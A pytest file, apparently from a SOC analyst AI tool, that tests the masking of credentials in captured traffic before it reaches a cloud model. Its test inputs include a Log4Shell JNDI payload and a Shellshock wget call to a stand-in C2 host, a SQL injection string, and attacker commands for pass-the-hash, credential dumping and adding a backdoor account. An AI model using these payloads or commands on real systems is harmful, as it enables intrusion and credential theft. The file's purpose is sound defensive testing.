"""Finding P16b of review 3: credentials of captured traffic never reach a cloud model.

The analyst egress guard and the Oracle case pass mask cookies, the values of
the Authorization and Proxy-Authorization headers, passwords in URLs and form
bodies, FTP passwords and API keys. The marker keeps the fact and the length
of the value. The values are harmless test values.
"""

from __future__ import annotations

import json
from typing import Any

import pytest
from soc_ai.agent.egress_guard import EgressGuard
from soc_ai.oracle.credentials import marker, mask_credentials, mask_text

PASSWORD = "Winter2026!"
BASIC = "QWxhZGRpbjpvcGVu"
COOKIE = "sessionid=abc123"
FTP_PASSWORD = "s3cr3tftp"
SECRETS = (PASSWORD, BASIC, "abc123", FTP_PASSWORD, "eyJhbGciOi")


def _clean(out: Any) -> list[str]:
    text = out if isinstance(out, str) else json.dumps(out)
    return [s for s in SECRETS if s in text]


def _eve() -> dict[str, Any]:
    return {
        "event_type": "alert",
        "http": {
            "hostname": "www.example.com",
            "url": f"/login?user=jdoe&password={PASSWORD}",
            "request_headers": [
                {"name": "Authorization", "value": f"Basic {BASIC}"},
                {"name": "Cookie", "value": COOKIE},
                {"name": "User-Agent", "value": "curl/8.0"},
            ],
        },
        "ftp": {"command": "PASS", "command_data": FTP_PASSWORD},
        "payload_printable": (
            "POST /login HTTP/1.1\r\nHost: www.example.com\r\n"
            f"Authorization: Basic {BASIC}\r\nCookie: {COOKIE}\r\n"
            f"Proxy-Authorization: Basic {BASIC}\r\n\r\nusername=jdoe&password={PASSWORD}"
        ),
    }


def test_the_marker_keeps_the_length() -> None:
    assert marker("x" * 24) == "[credential removed, 24 characters]"
    assert marker("x") == "[credential removed, 1 character]"


@pytest.mark.parametrize(
    ("text", "kept"),
    [
        (f"Cookie: {COOKIE}", "Cookie: "),
        ("Set-Cookie: sid=abc123; Path=/", "Set-Cookie: "),
        (f"Authorization: Basic {BASIC}", "Authorization: Basic "),
        (f"Proxy-Authorization: Basic {BASIC}", "Proxy-Authorization: Basic "),
        ("curl -H 'Authorization: Bearer " + "eyJ" + "hbGciOiJIUzI1NiJ9.x' https://x", "Bearer "),
        (f"https://jdoe:{PASSWORD}@www.example.com/", "https://jdoe:"),
        (f"/login?user=jdoe&password={PASSWORD}&next=/", "user=jdoe&password="),
        (f"username=jdoe&pwd={PASSWORD}", "pwd="),
        (f'{{"password": "{PASSWORD}"}}', '"password": "'),
        (f"sshpass -p {PASSWORD} ssh x", "sshpass -p "),
        (f"mysql -u root -p{PASSWORD} db", "-p"),
        (f"net use \\\\srv\\c$ /user:CORP\\jdoe {PASSWORD}", "/user:CORP\\jdoe "),
        (f"--password {PASSWORD}", "--password "),
        ("key AKIA" + "ABCDEFGHIJKLMNOP in a log", "key "),
        ("token eyJ" + "hbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJlMTIz", "token "),
    ],
)
def test_each_text_form_is_masked(text: str, kept: str) -> None:
    out = mask_text(text)
    assert _clean(out) == [], out
    assert "AKIA" + "ABCDEFGHIJKLMNOP" not in out
    assert "[credential removed, " in out, out
    assert kept in out, out


def test_masking_is_idempotent() -> None:
    once = mask_text(f"Cookie: {COOKIE}\r\npassword={PASSWORD}")
    assert mask_text(once) == once


@pytest.mark.parametrize(
    "text",
    [
        "The password policy requires 12 characters.",
        "Cookie consent banner shown",
        "user=jdoe logged on",
        "tokens: 12",
    ],
)
def test_prose_and_names_stay(text: str) -> None:
    assert mask_text(text) == text


def test_structured_credentials_are_masked() -> None:
    out = mask_credentials(_eve())
    assert _clean(out) == [], out
    headers = out["http"]["request_headers"]
    assert headers[2]["value"] == "curl/8.0"
    assert headers[1]["value"] == marker(COOKIE)
    assert out["ftp"]["command_data"] == marker(FTP_PASSWORD)
    assert out["http"]["hostname"] == "www.example.com"


def test_the_rdp_cookie_is_a_user_name_and_stays() -> None:
    assert mask_credentials({"rdp": {"cookie": "jdoe"}}) == {"rdp": {"cookie": "jdoe"}}


def test_password_keys_are_masked() -> None:
    out = mask_credentials({"ftp": {"password": FTP_PASSWORD}, "db_password": PASSWORD})
    assert out == {"ftp": {"password": marker(FTP_PASSWORD)}, "db_password": marker(PASSWORD)}


def test_the_analyst_guard_masks_before_the_cloud_model() -> None:
    guard = EgressGuard(extra_hosts=(), extra_suffixes=())
    alert = {"id": "a1", "user": {"name": "jdoe"}, "message": json.dumps(_eve())}
    out = guard.sanitize_obj(alert)
    assert _clean(out) == [], out
    assert "jdoe" not in json.dumps(out)
    text = guard.sanitize_text(_eve()["payload_printable"])
    assert _clean(text) == [], text
    # The strict mode reads the marker as no residue.
    assert guard.residue(text) == []


def test_the_oracle_case_masks_before_the_cloud_model() -> None:
    from soc_ai.oracle.client import sanitize_initial_payload
    from soc_ai.oracle.sanitize import Mapping, unsafe_residue

    case = {"alert_summary": _eve(), "loop_evidence": f"The login sent password={PASSWORD}."}
    out = sanitize_initial_payload(
        case,
        Mapping(),
        allowlist=(),
        extra_hosts=(),
        extra_suffixes=(),
        no_propagate=set(),
        guard=None,
    )
    assert _clean(out) == [], out
    assert unsafe_residue(json.dumps(out), allowlist=(), extra_hosts=(), extra_suffixes=()) == []


def test_the_oracle_tool_result_is_masked() -> None:
    from soc_ai.oracle.client import OracleToolGuard
    from soc_ai.oracle.sanitize import Mapping

    guard = OracleToolGuard(
        mapping=Mapping(), extra_hosts=(), extra_suffixes=(), allowlist=(), no_propagate=set()
    )
    out = guard.sanitize_obj({"hits": [_eve()]}, tool_name="t_get_event_raw")
    assert _clean(out) == [], out


def test_masking_scales_linearly_on_hostile_runs() -> None:
    """Asserts scaling, not wall clock, as tests/test_oracle_credential_redaction.py does."""
    from tests.scaling import LINEAR_BOUND, SCALE_STEP, scaling

    def build(n: int) -> str:
        return (
            "user="
            + ("a-" * n)
            + ("z-" * n)
            + ("w." * n)
            + ("mysql " * n)
            + ("a:" * n)
            + ("curl -u " * n)
            + ("net user " * n)
            + ("x.py a:" * n)
            + ("schtasks " * n)
            + ("psexec " * n)
            + ('name="password"\n' * n)
            + ("PASS " * n)
            + (("-----BEGIN " + "PRIVATE KEY-----") * n)
            + ("Cookie: ${a=" * n)
        )

    mask_text(build(50))
    ratio = scaling(mask_text, build(5_000), build(5_000 * SCALE_STEP), rounds=5)
    assert ratio < LINEAR_BOUND, f"masking scaled {ratio:.2f}x on {SCALE_STEP}x input"


# --- Review of P16b, R6: the forms of captured traffic and of process logs ---

SECRET = "Hunter2x"


@pytest.mark.parametrize(
    "text",
    [
        f"USER jdoe\r\nPASS {SECRET}\r\n",
        f"PASS {SECRET}",
        f"login: jdoe\r\nPassword: {SECRET}\r\n",
        f"username: jdoe\npassword: {SECRET}\n",
        f'--b\r\nContent-Disposition: form-data; name="password"\r\n\r\n{SECRET}\r\n--b--',
        f'{{"user": "jdoe", "pass": "{SECRET}"}}',
        f'{{"user": "jdoe", "pw": "{SECRET}"}}',
        f'{{"newPassword": "{SECRET}", "passwordConfirm": "{SECRET}"}}',
        f'{{\\"Authorization\\": \\"Bearer {SECRET}\\"}}',
        f"method=GET authorization=Bearer {SECRET} status=200",
        f'headers: {{"Authorization": "Bearer {SECRET}", "X": 1}}',
        f'headers: {{"Cookie": "sid={SECRET}", "X": 1}}',
        f"X-Vault-Token: {SECRET}",
        f"GET /api?key={SECRET}",
        f"GET /blob?sv=2020&sig={SECRET}",
        f"GET /cb?code={SECRET}&state=1",
        f"GET /x;jsessionid={SECRET}",
        f"curl -u jdoe:{SECRET} https://www.example.com/",
        f"wmic /node:srv /user:jdoe /password:{SECRET} process call create cmd",
        f"psexec \\\\srv -u jdoe -p {SECRET} cmd",
        f"net user backdoor {SECRET} /add",
        f"schtasks /create /ru jdoe /rp {SECRET} /tn x",
        f"cmdkey /add:srv /user:jdoe /pass:{SECRET}",
        f"smbclient //srv/share -U jdoe%{SECRET}",
        f"xfreerdp /u:jdoe /p:{SECRET} /v:srv",
        f"secretsdump.py CORP/jdoe:{SECRET}@10.0.0.5",
        f"sekurlsa::pth /user:jdoe /ntlm:{SECRET}",
        "-----BEGIN RSA " + f"PRIVATE KEY-----\nMII{SECRET}\n-----END RSA PRIVATE KEY-----",
        f"AWS_SECRET_ACCESS_KEY={SECRET}",
        f"a001 LOGIN jdoe {SECRET}",
        f"AUTH PLAIN {SECRET}AAAA",
        f"snmpwalk -c {SECRET} -v2c 10.0.0.5",
        f"ldapsearch -D cn=admin -w {SECRET}",
        f'ConvertTo-SecureString "{SECRET}" -AsPlainText -Force',
    ],
)
def test_each_form_of_captured_traffic_is_masked(text: str) -> None:
    out = mask_text(text)
    assert SECRET not in out, out
    assert "[credential removed, " in out, out
    assert mask_text(out) == out


@pytest.mark.parametrize(
    "obj",
    [
        {"snmp": {"community": SECRET}},
        {"password": {"value": SECRET}},
        {"form": {"user": "jdoe", "pass": SECRET}},
        {"form": {"pw": SECRET}},
        {"params": [{"name": "password", "value": SECRET}]},
        {"http": {"request_headers": [{"name": "X-Vault-Token", "value": SECRET}]}},
    ],
)
def test_each_structured_form_is_masked(obj: dict[str, Any]) -> None:
    out = mask_credentials(obj)
    assert SECRET not in json.dumps(out), out
    assert "[credential removed, " in json.dumps(out), out


def test_the_guard_masks_a_raw_ftp_login() -> None:
    guard = EgressGuard(extra_hosts=(), extra_suffixes=())
    out = guard.sanitize_obj({"payload_printable": f"USER jdoe\r\nPASS {SECRET}\r\n"})
    assert SECRET not in json.dumps(out), out


# --- Review of P16b, R5: the exploit is the evidence, and prose stays -------

JNDI = "${jndi:ldap://evil-c2.example.net:1389/Exploit}"


@pytest.mark.parametrize(
    "text",
    [
        f"GET / HTTP/1.1\r\nHost: shop.example.com\r\nCookie: {JNDI}\r\n\r\n",
        f"GET / HTTP/1.1\r\nAuthorization: Bearer {JNDI}\r\n\r\n",
        f"X-Api-Key: {JNDI}",
        "Cookie: () { :; }; /bin/bash -c wget http://evil-c2.example.net/x.sh",
        "username=admin&password=x%27+OR+%271%27%3D%271%27--",
    ],
)
def test_an_exploit_in_a_credential_value_stays(text: str) -> None:
    assert mask_text(text) == text


def test_a_cookie_keeps_the_exploit_pair_and_loses_the_session() -> None:
    out = mask_text(f"Cookie: sid=abc123; x={JNDI}")
    assert "abc123" not in out, out
    assert JNDI in out, out


def test_an_exploit_in_a_cookie_field_stays() -> None:
    out = mask_credentials({"http": {"cookie": JNDI, "hostname": "shop.example.com"}})
    assert out["http"]["cookie"] == JNDI


@pytest.mark.parametrize(
    "text",
    [
        "Why does this request carry an Authorization: header at all?",
        "The Cookie: line looks odd. Did jdoe log on?",
        "I ran `http.cookie: *jndi* AND destination.ip: 8.8.8.8` and found 3 events.",
        "password: the account password was sprayed",
        "exit code=1 after the run of the script",
    ],
)
def test_prose_that_names_a_header_stays(text: str) -> None:
    assert mask_text(text) == text
    guard = EgressGuard(extra_hosts=(), extra_suffixes=())
    assert "[credential removed" not in guard.sanitize_text(text)
